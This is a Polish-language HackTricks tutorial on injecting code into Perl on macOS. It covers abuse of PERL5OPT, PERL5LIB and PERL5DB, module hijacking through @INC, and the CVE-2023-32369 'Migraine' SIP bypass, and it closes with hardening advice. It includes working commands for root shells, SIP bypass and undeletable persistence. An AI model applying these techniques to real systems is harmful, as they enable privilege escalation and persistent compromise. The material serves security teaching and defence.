# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Wstrzykiwanie do aplikacji Perl w macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Za pomocą zmiennych środowiskowych `PERL5OPT` i `PERL5LIB`

Używając zmiennej środowiskowej **`PERL5OPT`** , można sprawić, że **Perl** wykona dowolne polecenia podczas uruchamiania interpretera (nawet **przed** przetworzeniem pierwszego wiersza docelowego skryptu).  
Na przykład utwórz ten skrypt:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Teraz **wyeksportuj zmienną środowiskową** i uruchom skrypt **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Innym rozwiązaniem jest utworzenie modułu Perla (np. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Następnie użyj zmiennych środowiskowych, aby moduł został automatycznie znaleziony i załadowany:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Inne interesujące zmienne środowiskowe

- **`PERL5DB`** – gdy interpreter zostanie uruchomiony z flagą **`-d`** (debuggera), zawartość zmiennej `PERL5DB` jest wykonywana jako kod Perla *wewnątrz* kontekstu debuggera.  
  Jeśli możesz wpływać zarówno na środowisko, **jak i** flagi wiersza poleceń uprzywilejowanego procesu Perla, możesz zrobić coś takiego:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – w systemie Windows ta zmienna określa, którego pliku wykonywalnego powłoki użyje Perl, gdy będzie musiał ją uruchomić. Wspominamy o niej wyłącznie dla kompletności, ponieważ nie ma znaczenia w macOS.

Chociaż `PERL5DB` wymaga przełącznika `-d`, często spotyka się skrypty konserwacyjne lub instalacyjne uruchamiane jako *root* z włączoną tą flagą na potrzeby szczegółowego debugowania, co sprawia, że ta zmienna może posłużyć do eskalacji uprawnień.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Za pośrednictwem zależności (nadużycie @INC)

Można wyświetlić ścieżki dołączania, które Perl będzie przeszukiwać (**`@INC`**), uruchamiając:

```bash
perl -e 'print join("\n", @INC)'
```

Typowy wynik w macOS 13/14 wygląda tak:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Niektóre ze zwróconych folderów nawet nie istnieją, jednak **`/Library/Perl/5.30`** istnieje, *nie* jest chroniony przez SIP i znajduje się *przed* folderami chronionymi przez SIP. Dlatego, jeśli możesz zapisywać jako *root* , możesz umieścić złośliwy moduł (np. `File/Basename.pm`), który będzie *w pierwszej kolejności* ładowany przez każdy uprzywilejowany skrypt importujący ten moduł.

> [!WARNING]
> Do zapisu w `/Library/Perl` nadal potrzebujesz uprawnień **root** , a macOS wyświetli monit **TCC** z prośbą o przyznanie procesowi wykonującemu zapis uprawnienia *Pełny dostęp do dysku* .

Na przykład, jeśli skrypt importuje **`use File::Basename;`** , można utworzyć plik `/Library/Perl/5.30/File/Basename.pm` zawierający kod kontrolowany przez atakującego.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Obejście SIP za pomocą Asystenta migracji (CVE-2023-32369 „Migraine”)

W maju 2023 r. Microsoft ujawnił podatność **CVE-2023-32369**, nazywaną **Migraine** — technikę po uzyskaniu dostępu, która pozwala atakującemu z uprawnieniami *root* całkowicie **ominąć ochronę integralności systemu (SIP)**.  
Podatnym komponentem jest **`systemmigrationd`**, demon z uprawnieniem **`com.apple.rootless.install.heritable`**. Każdy proces potomny uruchomiony przez tego demona dziedziczy to uprawnienie, a zatem działa **poza** ograniczeniami SIP.<sup>[[1]](#references)</sup>

Wśród procesów potomnych zidentyfikowanych przez badaczy znajduje się podpisany przez Apple interpreter:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Ponieważ Perl respektuje `PERL5OPT` (a Bash respektuje `BASH_ENV`), wystarczy zatruć *środowisko* demona, aby uzyskać możliwość wykonywania dowolnego kodu w kontekście bez SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Gdy uruchamia się `migrateLocalKDC`, `/usr/bin/perl` startuje ze złośliwą zmienną `PERL5OPT` i wykonuje `/private/tmp/migraine.sh` *przed ponownym włączeniem SIP*. Za pomocą tego skryptu można na przykład skopiować ładunek do **`/System/Library/LaunchDaemons`** lub przypisać plikowi rozszerzony atrybut `com.apple.rootless`, aby **nie można go było usunąć**.

Apple naprawiło ten problem w systemach macOS **Ventura 13.4**, **Monterey 12.6.6** i **Big Sur 11.7.7**, ale starsze lub niezaktualizowane systemy nadal są podatne na ataki.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Zalecenia dotyczące utwardzania zabezpieczeń

1. **Wyczyść niebezpieczne zmienne** – uprzywilejowane launchdaemony lub zadania cron powinny uruchamiać się w czystym środowisku (`launchctl unsetenv PERL5OPT`, `env -i` itp.).
2. **Unikaj uruchamiania interpreterów jako root** , chyba że jest to absolutnie konieczne. Używaj skompilowanych plików binarnych lub jak najwcześniej odbieraj uprawnienia.
3. **Uruchamiaj skrypty dostawcy z opcją `-T` (tryb kontroli skażenia)** , aby Perl ignorował `PERL5OPT` i inne niebezpieczne przełączniki, gdy włączona jest kontrola skażenia.
4. **Aktualizuj macOS** – obecne wersje są w pełni zabezpieczone przed „Migraine”.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Blog Microsoft Security – nowa luka w macOS, Migraine, może ominąć ochronę integralności systemu (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: część 1 – obejście SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
